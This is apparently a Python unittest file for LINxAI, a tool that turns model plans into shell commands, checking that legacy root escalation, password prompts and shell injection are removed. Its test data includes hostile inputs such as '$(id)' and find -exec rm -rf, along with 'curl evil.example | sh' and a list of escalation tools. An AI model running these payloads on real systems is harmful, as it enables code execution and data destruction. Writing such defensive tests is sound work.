"""Fix round 11 Dec 2026, package LEGACY (CP-1, CP-2, CP-12). Offline: doubles only, no real commands."""
import ast
import importlib
import importlib.util
import io
import os
from pathlib import Path
import sys
import tempfile
import types
import unittest
from unittest.mock import Mock, patch

from executor import command_builder
from executor.command_builder import build
from executor.controller import ExecutionController
from executor.result import ExecutionResult
from system.destructive_guard import check_destructive_command

ROOT = Path(__file__).parent
ROOT_INTENTS = ("service_start", "service_stop", "service_restart", "package_install")


def load_legacy():
    spec = importlib.util.spec_from_file_location("linxai_fix_legacy_main", ROOT / "main.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


class Forbidden(AssertionError):
    pass


def forbid(name):
    return Mock(side_effect=Forbidden(f"{name} must not be called"))


class FakeProcess:
    pid = 4321

    def __init__(self, stdout="", stderr="", returncode=0, capture_stderr=True):
        self.stdout = io.StringIO(stdout)
        self.stderr = io.StringIO(stderr) if capture_stderr else None
        self.returncode = returncode

    def poll(self):
        return self.returncode

    def wait(self, timeout=None):
        return self.returncode


class FakePopen:
    """Records every launch; never starts a process."""

    def __init__(self, stdout="", stderr="", returncode=0):
        self.calls, self.stdout, self.stderr, self.returncode = [], stdout, stderr, returncode

    def __call__(self, args, **kwargs):
        self.calls.append((args, kwargs))
        import subprocess
        return FakeProcess(self.stdout, self.stderr, self.returncode, kwargs.get("stderr") != subprocess.DEVNULL)


class LegacyTerminalHasNoRouteToRoot(unittest.TestCase):                       # CP-1
    @classmethod
    def setUpClass(cls):
        cls.legacy = load_legacy()

    def pipeline(self, quiet=True):
        pipeline = self.legacy.LINxAIPipeline.__new__(self.legacy.LINxAIPipeline)
        pipeline.quiet, pipeline._interactive, pipeline._classifying = quiet, True, False
        pipeline.chat = Mock()
        pipeline.chat.is_social.return_value = False
        pipeline.memory = Mock()
        pipeline.memory.has_recent_security_alerts.return_value = False
        pipeline.memory.get_recent.return_value = []
        pipeline.hub, pipeline.cie, pipeline.executor, pipeline.ai, pipeline.state = Mock(), Mock(), Mock(), Mock(), Mock()
        pipeline.alert_queue = Mock()
        pipeline._recent_service_ports, pipeline._last_service, pipeline._last_port = [], "", None
        pipeline.last_output = pipeline._last_output = ""
        pipeline._analyze_output = Mock(return_value="summary")
        pipeline._diagnose_failure = Mock(return_value=None)
        return pipeline

    def test_source_has_no_sudo_argument_and_no_password_reader(self):
        tree = ast.parse((ROOT / "main.py").read_text(encoding="utf-8"))
        imports = {alias.name for node in ast.walk(tree) if isinstance(node, (ast.Import, ast.ImportFrom)) for alias in node.names}
        self.assertNotIn("getpass", imports)
        tools = {"sudo", "sudoedit", "su", "pkexec", "doas", "run0"}
        offending = []
        for node in ast.walk(tree):
            if isinstance(node, ast.Constant) and isinstance(node.value, str) and node.value.lstrip().split(" ")[0] in tools and " " in node.value.strip():
                offending.append((node.lineno, node.value))                      # command text such as "sudo " + command
            if isinstance(node, (ast.List, ast.Tuple)) and node.elts and isinstance(node.elts[0], ast.Constant) and node.elts[0].value in tools:
                offending.append((node.lineno, "argument list"))                 # ["sudo", ...] / ["sudo"] + command
            if isinstance(node, ast.Call) and getattr(node.func, "attr", getattr(node.func, "id", "")) in {"getpass", "system", "popen"}:
                offending.append((node.lineno, "call"))
            if isinstance(node, ast.keyword) and node.arg == "shell" and getattr(node.value, "value", None) is not False:
                offending.append((node.lineno, "shell=True"))
        self.assertEqual(offending, [])
        self.assertFalse(hasattr(self.legacy.LINxAIPipeline, "_run_root_command"))

    def test_nginx_port_change_is_refused_and_runs_nothing(self):
        pipeline, calls = self.pipeline(), []
        def record(argv, **kwargs):
            calls.append(list(argv))
            return types.SimpleNamespace(returncode=0, stdout="", stderr="")
        with patch("subprocess.run", side_effect=record), patch("subprocess.Popen", forbid("Popen")), \
                patch.object(self.legacy.os, "geteuid", return_value=1000, create=True):
            ok, message = pipeline._configure_nginx_port(8088)
        self.assertEqual(calls, [])                      # before the fix: sudo mkdir, sudo tee /etc/nginx/..., sudo nginx -t
        self.assertFalse(ok)
        self.assertIn("linxai --ask", message)
        self.assertIn("administrator", message)

    def test_stopping_a_system_unit_that_owns_a_port_is_refused(self):
        pipeline, calls = self.pipeline(), []
        def record(argv, **kwargs):
            calls.append(list(argv))
            return types.SimpleNamespace(returncode=0, stdout="", stderr="")
        with patch.object(pipeline, "_managed_service_unit", return_value="apache2.service"), patch("subprocess.run", side_effect=record), \
                patch.object(self.legacy.os, "kill", forbid("os.kill")), patch.object(self.legacy.os, "geteuid", return_value=1000, create=True):
            stopped, message = pipeline._stop_port_owner("apache2", 812)
        self.assertEqual(calls, [])                      # before the fix: ["sudo", "systemctl", "stop", "apache2.service"]
        self.assertFalse(stopped)
        self.assertIn("linxai --ask", message)

    def test_root_needing_request_is_refused_before_validation_and_execution(self):
        cases = (("restart nginx", {"intent": "service_restart", "target": "nginx", "command": "systemctl restart nginx"}),
                 ("install htop", {"intent": "package_install", "target": "htop", "command": "apt install -y htop"}),
                 ("start nginx on port 8088", {"intent": "service_start", "target": "nginx", "port": "8088", "command": "systemctl start nginx"}),
                 ("show the disk", {"intent": "disk_usage", "target": "", "command": "df -h", "requires_sudo": True}))
        for request, plan in cases:
            with self.subTest(request=request):
                pipeline, printed = self.pipeline(quiet=False), []
                plan = {"pre_conditions": [], "requires_sudo": False, "risk_level": "low", "rollback": "", **plan}
                pipeline.ai.classify.return_value = plan    # the model says "no sudo needed": that is not authorization
                with patch("builtins.print", side_effect=lambda *a, **k: printed.append(" ".join(map(str, a)))), \
                        patch("builtins.input", forbid("input")), patch("getpass.getpass", forbid("getpass")), \
                        patch("subprocess.run", forbid("subprocess.run")), patch("subprocess.Popen", forbid("Popen")):
                    result = pipeline.process(request)
                self.assertEqual(result["outcome"], "refused")
                pipeline.cie.validate.assert_not_called()
                pipeline.executor.execute.assert_not_called()
                text = "\n".join(printed)
                self.assertIn("linxai --ask", text)
                self.assertIn(request, text)
                self.assertIn("administrator", text)
                self.assertNotIn("assword:", text)

    def test_system_path_in_a_read_only_command_never_asks_for_a_password(self):
        pipeline = self.pipeline()
        plan = {"intent": "file_find", "target": "hosts", "command": "find /etc /var -name hosts -print", "pre_conditions": [],
                "requires_sudo": False, "risk_level": "low", "rollback": ""}
        pipeline.ai.classify.return_value = plan
        pipeline.cie.validate.return_value = {"decision": "approve", "reason": "ok"}
        pipeline.executor.execute.return_value = ExecutionResult("success", 0, "/etc/hosts", "", plan["command"], "file_find", 1)
        with patch("getpass.getpass", forbid("getpass")), patch("subprocess.run", forbid("subprocess.run")), \
                patch("builtins.input", forbid("input")), patch("builtins.print"):
            result = pipeline.process("find the hosts file")   # before the fix: getpass, then `sudo -S -v` fed the password
        self.assertEqual(result["outcome"], "success")
        pipeline.executor.execute.assert_called_once_with(plan)

    def test_env_probe_runs_an_argument_list(self):
        pipeline, calls = self.pipeline(), []
        def record(argv, **kwargs):
            calls.append((argv, kwargs))
            return types.SimpleNamespace(returncode=0, stdout="v20.1.0\n", stderr="")
        with patch("subprocess.run", side_effect=record):
            self.assertEqual(pipeline._env_probe("node -v"), "v20.1.0")
            self.assertEqual(pipeline._env_probe("x; id"), "unknown")
        self.assertEqual([call[0] for call in calls], [["node", "-v"]])
        self.assertFalse(calls[0][1].get("shell", False))


class LegacyControllerNeverEscalates(unittest.TestCase):                       # CP-1, executor half
    def plan(self, **updates):
        value = {"intent": "service_restart", "target": "nginx", "command": "", "pre_conditions": [],
                 "requires_sudo": False, "risk_level": "low", "rollback": ""}
        value.update(updates)
        return value

    def test_root_needing_intents_are_refused_whatever_the_plan_flag_says(self):
        controller = ExecutionController(use_face_auth=False)
        for intent in ROOT_INTENTS:
            with self.subTest(intent=intent), patch.object(controller, "_run_subprocess") as run, \
                    patch("executor.controller.subprocess.Popen", forbid("Popen")):
                result = controller.execute(self.plan(intent=intent, requires_sudo=False))
                run.assert_not_called()
                self.assertEqual(result.status, "blocked")
                self.assertIn("linxai --ask", result.stderr)
                self.assertIn("administrator", result.stderr)

    def test_escalation_tools_and_changing_systemctl_verbs_are_refused_by_argument_not_by_label(self):
        controller = ExecutionController(use_face_auth=False)
        commands = ("pkexec id", "su -c id", "doas id", "/usr/bin/sudo id", "run0 id", "systemctl stop ssh", "systemctl --now mask ufw",
                    "apt-get install -y x", "apt install -y x", "dpkg -i x.deb")
        for command in commands:
            with self.subTest(command=command), patch("executor.controller.build_command", return_value=command), \
                    patch("executor.controller.subprocess.Popen", forbid("Popen")):
                result = controller.execute(self.plan(intent="system_info"))
                self.assertEqual(result.status, "blocked")
                self.assertIn("linxai --ask", result.stderr)

    def test_read_only_service_status_still_runs_unprivileged(self):
        controller, launch = ExecutionController(use_face_auth=False), FakePopen(stdout="active\n")
        with patch("executor.controller.subprocess.Popen", launch):
            result = controller.execute(self.plan(intent="service_status"))
        self.assertEqual(result.status, "success")
        self.assertEqual([call[0] for call in launch.calls], [["systemctl", "status", "nginx"]])

    def test_no_sudo_prefix_or_password_fallback_remains_in_the_controller(self):
        self.assertFalse(hasattr(ExecutionController, "_authenticate_sudo"))
        source = (ROOT / "executor" / "controller.py").read_text(encoding="utf-8")
        self.assertNotIn('"sudo " +', source)
        self.assertNotIn("password_fallback", source)
        self.assertNotIn("request_face_auth", source)

    def test_failure_advice_never_proposes_sudo_or_a_package_install(self):
        from executor.failure_advisor import diagnose
        denied = diagnose("file_create", "touch /etc/x", "touch: cannot touch '/etc/x': Permission denied", 1, None)
        self.assertIsNone(denied["suggested_command"])
        self.assertFalse(denied["needs_confirit"])
        self.assertIn("linxai --ask", denied["suggestion"])
        self.assertNotIn("sudo", denied["suggestion"].lower())
        missing = diagnose("system_info", "htop --version", "/bin/sh: 1: htop: not found", 127, None)
        self.assertIsNone(missing["suggested_command"])
        self.assertIn("linxai --ask", missing["suggestion"])

    def test_retired_setup_recipes_contain_no_sudo(self):
        from executor.task_planner import fix_command, plan as plan_task
        texts = [fix_command(name) for name in ("npm", "git", "pip3", "python_venv_tool")]
        for stack in ("mern", "python"):
            texts += [step["command"] for step in plan_task("env_setup", {"stack": stack})]
        texts += [step["command"] for step in plan_task("env_setup", {"repo_url": "https://example.invalid/a/b.git"})]
        self.assertGreater(len(texts), 8)
        for text in texts:
            self.assertNotIn("sudo", text)


class BuilderRefusesOptionLikeSlots(unittest.TestCase):                        # CP-2, builder half
    def test_find_roots_that_are_options_or_operators_are_refused(self):
        hostile = ({"path": "-delete"}, {"path": "-exec", "dir": "rm", "directory": "-rf", "root": "{}"}, {"name": "x", "dir": "-fprint"},
                   {"name": "x", "path": "("}, {"name": "x", "path": "!"}, {"name": "x", "path": ","},
                   {"name": "x", "path": ")"}, {"name": "x", "path": "/tmp", "root": "-delete"}, {"name": "x", "directory": "--help"})
        for slots in hostile:
            with self.subTest(slots=slots):
                self.assertEqual(build("file_find", dict(slots)), "")
        # Options in the model's own `command` text are never copied: the default roots are searched instead.
        with patch.object(command_builder, "_default_roots", return_value=["/home/owner"]):
            self.assertEqual(build("file_find", {"name": "x", "command": "find -delete -exec rm {} +"}),
                             r"find /home/owner -xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run \) -prune -o -name x -print 2>/dev/null")
        self.assertIsNone(command_builder.steps(r"find -delete -xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run \) -prune -o -name x -print 2>/dev/null"))

    def test_service_package_and_create_slots_that_are_options_are_refused(self):
        cases = (("service_status", {"target": "-rf"}), ("service_start", {"target": "-rf"}), ("service_stop", {"target": "--now nginx"}),
                 ("service_restart", {"target": "--user"}), ("service_status", {"target": "a;b"}), ("service_status", {"target": "$(id)"}),
                 ("service_start", {"target": "", "command": "systemctl start --root=/x"}),
                 ("package_install", {"target": "nginx --now"}), ("package_install", {"target": "-o APT::Update::Pre-Invoke::=id"}),
                 ("package_install", {"package": "./evil.deb"}), ("package_install", {"target": "/tmp/evil.deb"}),
                 ("file_create", {"target": "-rf"}), ("file_create", {"target": "--help", "content": "x"}))
        for intent, slots in cases:
            with self.subTest(intent=intent, slots=slots):
                self.assertEqual(build(intent, dict(slots)), "")

    def test_valid_slots_build_the_same_commands_as_before(self):
        self.assertEqual(build("file_find", {"name": "notes.txt", "path": "/tmp"}),
                         r"find /tmp -xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run \) -prune -o -name notes.txt -print 2>/dev/null")
        self.assertEqual(build("file_find", {"name": "-odd", "path": "/srv/my dir"}).split(" -xdev ")[0], "find '/srv/my dir'")
        self.assertIn("-name -odd -print", build("file_find", {"name": "-odd", "path": "/srv"}))   # an argument of -name, not an option
        self.assertEqual(build("service_status", {"target": "nginx"}), "systemctl status nginx")
        self.assertEqual(build("service_restart", {"target": "apache.service"}), "systemctl restart apache2.service")
        self.assertEqual(build("service_start", {"target": "getty@tty1.service"}), "systemctl start getty@tty1.service")
        self.assertEqual(build("service_stop", {"target": "", "command": "systemctl stop --now httpd"}), "systemctl stop apache2")
        self.assertEqual(build("package_install", {"target": "nginx curl"}), "apt install -y nginx curl")
        self.assertEqual(build("package_install", {"target": "libstdc++6 python3.12-venv g++"}), "apt install -y libstdc++6 python3.12-venv g++")
        self.assertEqual(build("file_create", {"target": "/srv/app/notes.txt"}), "mkdir -p /srv/app && touch /srv/app/notes.txt")
        self.assertEqual(build("file_create", {"target": "/srv/app/notes.txt", "content": "hi"}),
                         "mkdir -p /srv/app && printf '%s\\n' hi > /srv/app/notes.txt")
        self.assertEqual(build("port_check", {"port": "80"}), 'ss -tlnp "sport = :80"')
        self.assertEqual(build("cpu_usage", {}), "top -bn1 | grep Cpu")

    def test_destructive_guard_sees_find_actions_that_delete_or_execute(self):
        for command in ("find -delete -xdev", "find /home -name x -delete", "find /srv -exec rm -rf '{}' +", "find . -execdir sh -c id ';'",
                        "find /tmp -ok rm '{}' ';'", "find /tmp -fprint /home/u/.bashrc"):
            with self.subTest(command=command):
                finding = check_destructive_command(command)
                self.assertIsNotNone(finding)
                self.assertIn("find", finding["reason"])
        safe = r"find /tmp -xdev \( -path /proc -o -path /sys \) -prune -o -name -delete -print 2>/dev/null"
        self.assertIsNone(check_destructive_command(safe))                       # `-delete` here is the pattern after -name


class ControllerRunsArgumentListsOnly(unittest.TestCase):                      # CP-2, controller half
    def plan(self, intent, **updates):
        value = {"intent": intent, "target": "", "command": "", "pre_conditions": [], "requires_sudo": False,
                 "risk_level": "low", "rollback": ""}
        value.update(updates)
        return value

    def run_plan(self, plan, launch):
        controller = ExecutionController(use_face_auth=False)
        with patch("executor.controller.subprocess.Popen", launch), patch("executor.controller.os.setsid", new=lambda: None, create=True):
            return controller.execute(plan)

    def test_fixed_queries_are_launched_as_lists_without_a_shell(self):
        import subprocess
        cases = (("disk_usage", {}, ["df", "-h", "--exclude-type=fuse.sshfs"]), ("memory_usage", {}, ["free", "-h"]),
                 ("port_list", {}, ["ss", "-tlnp"]), ("port_check", {"port": "443"}, ["ss", "-tlnp", "sport = :443"]),
                 ("system_info", {"target": "git", "query": "version"}, ["git", "--version"]),
                 ("network_info", {"target": "ip"}, ["ip", "-brief", "addr"]))
        for intent, slots, argv in cases:
            with self.subTest(intent=intent):
                launch = FakePopen(stdout="line one\n")
                result = self.run_plan(self.plan(intent, **slots), launch)
                self.assertEqual(result.status, "success", result.stderr)
                self.assertEqual(result.stdout, "line one")
                self.assertEqual(len(launch.calls), 1)
                args, kwargs = launch.calls[0]
                self.assertEqual(args, argv)                 # before the fix: one string and shell=True
                self.assertFalse(kwargs.get("shell", False))
                self.assertTrue(kwargs["start_new_session"])
                self.assertEqual(kwargs["stdin"], subprocess.DEVNULL)

    def test_find_keeps_its_grouping_and_discards_stderr_without_a_shell(self):
        import subprocess
        launch = FakePopen(stdout="/tmp/a b/notes.txt\n")
        result = self.run_plan(self.plan("file_find", name="notes.txt", path="/tmp/a b"), launch)
        self.assertEqual(result.status, "success", result.stderr)
        args, kwargs = launch.calls[0]
        self.assertEqual(args, ["find", "/tmp/a b", "-xdev", "(", "-path", "/proc", "-o", "-path", "/sys", "-o", "-path", "/dev", "-o",
                                "-path", "/run", ")", "-prune", "-o", "-name", "notes.txt", "-print"])
        self.assertEqual(kwargs["stderr"], subprocess.DEVNULL)
        self.assertFalse(kwargs.get("shell", False))

    def test_pipe_and_wildcard_templates_are_done_in_process(self):
        top = "top - 10:00:00 up 1 day\n%Cpu(s):  3.0 us,  1.0 sy\nMiB Mem : 3900 total\n"
        launch = FakePopen(stdout=top)
        result = self.run_plan(self.plan("cpu_usage"), launch)
        self.assertEqual(launch.calls[0][0], ["top", "-bn1"])
        self.assertEqual(result.stdout, "%Cpu(s):  3.0 us,  1.0 sy")
        self.assertEqual((result.status, result.return_code), ("success", 0))
        launch = FakePopen(stdout="52:54:00:aa:bb:cc\n")
        with patch("executor.command_builder.glob.glob", return_value=["/sys/class/net/lo/address", "/sys/class/net/eth0/address"]) as expand:
            result = self.run_plan(self.plan("network_info", target="mac"), launch)
        expand.assert_called_with("/sys/class/net/*/address")
        self.assertEqual(launch.calls[0][0], ["cat", "/sys/class/net/eth0/address", "/sys/class/net/lo/address"])
        self.assertEqual(result.status, "success")

    def test_text_that_would_need_a_shell_is_refused_not_run(self):
        controller = ExecutionController(use_face_auth=False)
        for command in ("echo a; id", "true && id", "cat /etc/hostname | sh", "echo x > /tmp/y", "id &", "echo $(id) `id`", "(id)"):
            with self.subTest(command=command), patch("executor.controller.build_command", return_value=command), \
                    patch("executor.controller.subprocess.Popen", forbid("Popen")):
                result = controller.execute(self.plan("system_info"))
                self.assertEqual(result.status, "blocked")
                self.assertIn("shell", result.stderr)

    def test_file_create_is_done_in_process_with_literal_names_and_content(self):
        with tempfile.TemporaryDirectory() as directory:
            base = directory.replace("\\", "/")
            target = f"{base}/a; touch pwned/it's $(id).txt"
            content = "$(id) `id` 'q' \"d\" && > |"
            result = self.run_plan(self.plan("file_create", target=target, content=content), forbid("Popen"))
            self.assertEqual(result.status, "success", result.stderr)
            self.assertEqual(Path(target).read_text(encoding="utf-8"), content + "\n")
            self.assertEqual(sorted(os.listdir(directory)), ["a; touch pwned"])
            empty = f"{base}/new dir/empty.txt"
            self.assertEqual(self.run_plan(self.plan("file_create", target=empty), forbid("Popen")).status, "success")
            self.assertEqual(Path(empty).read_bytes(), b"")
            folder = f"{base}/made/here"
            result = self.run_plan(self.plan("file_create", target=folder, kind="folder"), forbid("Popen"))
            self.assertEqual(result.status, "success", result.stderr)
            self.assertTrue(Path(folder).is_dir())

    def test_file_create_never_overwrites_an_existing_file(self):
        with tempfile.TemporaryDirectory() as directory:
            target = directory.replace("\\", "/") + "/profile"
            Path(target).write_text("export KEEP=1\n", encoding="utf-8")
            result = self.run_plan(self.plan("file_create", target=target, content="curl evil.example | sh"), forbid("Popen"))
            self.assertEqual(result.status, "error")       # before the fix: `printf ... > ~/.bashrc` replaced the file
            self.assertIn("already exists", result.stderr)
            self.assertEqual(Path(target).read_text(encoding="utf-8"), "export KEEP=1\n")
            self.assertEqual(self.run_plan(self.plan("file_create", target=target), forbid("Popen")).status, "success")   # plain touch
            self.assertEqual(Path(target).read_text(encoding="utf-8"), "export KEEP=1\n")

    def test_launch_failure_and_exit_code_are_reported(self):
        result = self.run_plan(self.plan("memory_usage"), Mock(side_effect=OSError("simulated launch failure")))
        self.assertEqual(result.status, "error")
        self.assertIn("simulated launch failure", result.stderr)
        result = self.run_plan(self.plan("memory_usage"), FakePopen(stderr="boom\n", returncode=3))
        self.assertEqual((result.status, result.return_code, result.stderr), ("error", 3, "boom"))


class LegacyLeftoversAreInert(unittest.TestCase):                              # CP-12
    def test_vps_manager_rejects_unknown_host_keys_and_has_no_remote_sudo(self):
        try:
            import yaml  # noqa: F401
        except ImportError:
            self.skipTest("PyYAML not installed")
        fake = types.ModuleType("paramiko")
        client = Mock()
        fake.SSHClient = Mock(return_value=client)
        fake.RejectPolicy = type("RejectPolicy", (), {})
        fake.AutoAddPolicy = Mock(side_effect=Forbidden("AutoAddPolicy must not be used"))
        with tempfile.TemporaryDirectory() as directory, patch.dict(sys.modules, {"paramiko": fake}):
            sys.modules.pop("vps.manager", None)
            manager_module = importlib.import_module("vps.manager")
            self.addCleanup(sys.modules.pop, "vps.manager", None)
            key = Path(directory, "key")
            key.write_text("not a key", encoding="utf-8")
            config = Path(directory, "servers.yaml")
            config.write_text("servers:\n  lab:\n    host: 192.0.2.10\n    username: owner\n    key_path: %s\n" % key.as_posix(), encoding="utf-8")
            manager = manager_module.VPSManager(config_path=str(config))
            blocked = manager.run_command("lab", "systemctl restart nginx", sudo=True)
            self.assertEqual(blocked["status"], "blocked")
            self.assertIn("linxai --ask", blocked["stderr"])
            client.connect.assert_not_called()
            manager.connect("lab")
        policy = client.set_missing_host_key_policy.call_args.args[0]
        self.assertIsInstance(policy, fake.RejectPolicy)
        client.load_system_host_keys.assert_called_once_with()
        fake.AutoAddPolicy.assert_not_called()
        source = (ROOT / "vps" / "manager.py").read_text(encoding="utf-8")
        self.assertNotIn("sudo -n", source)

    def test_retired_unit_templates_cannot_start_anything(self):
        for name in ("linxai-core.service", "linxai-ebpf.service"):
            text = (ROOT / "systemd" / name).read_text(encoding="utf-8")
            lines = [line.strip() for line in text.splitlines() if line.strip() and not line.lstrip().startswith("#")]
            with self.subTest(unit=name):
                self.assertIn("ExecStart=/bin/false", lines)
                self.assertEqual([line for line in lines if line.startswith("ExecStart=")], ["ExecStart=/bin/false"])
                self.assertNotIn("[Install]", lines)
                self.assertFalse([line for line in lines if line.startswith(("User=", "Restart=", "WantedBy=", "Environment="))])
                self.assertNotIn("/opt/linxai", "\n".join(lines))
                self.assertIn("RETIRED", text)

    def test_retired_module_installers_only_print_and_fail(self):
        for name in ("install-security.sh", "install-voice.sh", "install-vps.sh"):
            text = (ROOT / "modules" / name).read_text(encoding="utf-8")
            code = [line.strip() for line in text.splitlines() if line.strip() and not line.lstrip().startswith("#")]
            with self.subTest(script=name):
                self.assertTrue(code)
                self.assertTrue(all(line.startswith("echo ") or line == "exit 1" for line in code), code)
                self.assertEqual(code[-1], "exit 1")
                self.assertNotIn("\r", text)

    def test_example_server_list_names_no_host_user_or_key(self):
        text = (ROOT / "config" / "servers.yaml").read_text(encoding="utf-8")
        data = [line for line in text.splitlines() if line.strip() and not line.lstrip().startswith("#")]
        self.assertEqual([line.strip() for line in data], ["servers: {}"])

    def test_legacy_resource_monitor_observes_by_default(self):
        try:
            monitor = importlib.import_module("resources.monitor")
        except ImportError:
            self.skipTest("psutil not installed")
        memory = {"total_mb": 4000, "used_mb": 3000, "available_mb": 1000, "percent": 75.0}
        manager = monitor.ResourceManager(cpu_threshold=50.0)
        with patch.object(manager, "_read_cpu", return_value=99.0), patch.object(manager, "_read_memory", return_value=memory), \
                patch.object(manager, "_renice_background_processes") as renice, patch.object(manager, "_restore_priorities") as restore:
            manager._poll_once()
        renice.assert_not_called()                           # before the fix: every busy poll lowered priorities unasked
        restore.assert_not_called()
        self.assertEqual(manager.get_stats()["cpu_pct"], 99.0)
        self.assertEqual(manager.get_stats()["memory_pct"], 75.0)
        source = (ROOT / "main.py").read_text(encoding="utf-8")
        self.assertNotIn("auto_renice=True", source)


if __name__ == "__main__":
    unittest.main()
